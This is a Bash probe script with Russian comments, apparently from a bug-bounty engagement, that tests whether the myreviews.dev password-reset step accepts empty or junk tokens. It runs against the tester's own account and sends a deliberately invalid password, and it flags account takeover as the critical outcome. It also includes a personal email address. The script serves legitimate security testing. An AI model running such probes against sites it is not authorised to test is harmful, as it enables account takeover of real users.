#!/usr/bin/env bash
# reset_token_probe.sh — Шаг 5 (часть 3): проверка токена на шаге сброса пароля.
#
# Логика: forgot-password двухшаговый — {email} -> письмо, {token,password} -> смена.
# Классическая ошибка: второй шаг не проверяет token (пустой/мусорный принимается).
# Проверяем ОТДЕЛЬНО от cмены пароля: есть ли валидация токена.
#
# Безопасность: НЕ передаём ни один из наших паролей. Шлём заведомо невалидный
# password ("Zz1!"), чтобы даже при успехе ничего не сломать.
# Целевой email — СВОЙ (ACC2).
#
# Порядок: сначала выясняем формат тела, потом поведение с мусорным токеном.
#
# Usage: bash _tools/reset_token_probe.sh   (читать ./.ai-out/reset_token.log)
set -u
cd "$(dirname "$0")/.." || exit 1
set -a; . ./.env; set +a

H_BB="X-Bug-Bounty: Al_x_Pv"
API="https://myreviews.dev/v1"
EM="alekparamonoff474@gmail.com"
PAUSE=1.5

p() { # p <label> <url-suffix> <curl args...>
  local label="$1" suffix="$2"; shift 2
  printf -- '--- %-52s ' "$label"
  curl -s -m 40 -g -X POST -H "$H_BB" "$@" \
    "$API/user/forgot-password$suffix" -o /tmp/rt.json -w 'http=%{http_code}\n'
  printf '    %s\n' "$(head -c 400 /tmp/rt.json)"
  sleep $PAUSE
}

echo "=== RESET TOKEN PROBE $(date -Is) ==="
echo "цель: свой ACC2, пароль НЕ меняем (шлём заведомо невалидный Zz1!)"

echo
echo "### A. формат шага 2 (token+password в query)"
p "A1 ?token=X&password=Zz1!" "?token=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa&password=Zz1%21"
p "A2 + ForgotPasswordForm обёртка" "?token=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa&password=Zz1%21&ForgotPasswordForm%5Btoken%5D=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa&ForgotPasswordForm%5Bpassword%5D=Zz1%21"

echo
echo "### B. пустой токен"
p "B1 ?token=&password=Zz1!" "?token=&password=Zz1%21"

echo
echo "### C. только email (шаг 1, для сверки кода ответа)"
p "C1 ?email=свой" "?email=$EM"

echo
echo "### D. Отличается ли «токен неверный» от «токен пустой»?"
echo "   A1 vs B1: если код/текст одинаковый -> токен валидируется единообразно."
echo "   Если B1 = 200/«пароль изменён» -> КРИТИЧНО: сброс без токена (ATO любого аккаунта)."

echo
echo "### E. Проверка, что пароль ACC2 НЕ изменился (пробуем текущим паролем логин НЕ делаем)"
echo "   (пароль не менялся намеренно: логин не требуется)"
echo
echo "=== END ==="